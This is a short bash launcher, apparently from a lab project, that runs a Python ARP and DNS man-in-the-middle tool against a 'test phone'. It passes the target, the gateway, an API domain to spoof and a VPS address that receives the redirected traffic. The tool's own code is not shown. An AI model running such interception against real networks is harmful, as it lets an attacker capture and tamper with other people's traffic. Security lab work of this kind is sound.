#!/usr/bin/env bash
# Phase 4+5: run the Python ARP+DNS MITM against the test phone.
# Lab use only. Run as root. Source lab.env first.
set -euo pipefail
: "${IFACE:?}" "${TARGET_IP:?}" "${GATEWAY_IP:?}" "${API_DOMAIN:?}" "${VPS_IP:?}"
cd "$(dirname "$0")"

exec python3 mitm.py \
  --iface "${IFACE}" \
  --target "${TARGET_IP}" \
  --gateway "${GATEWAY_IP}" \
  --domain "${API_DOMAIN}" \
  --vps-ip "${VPS_IP}"
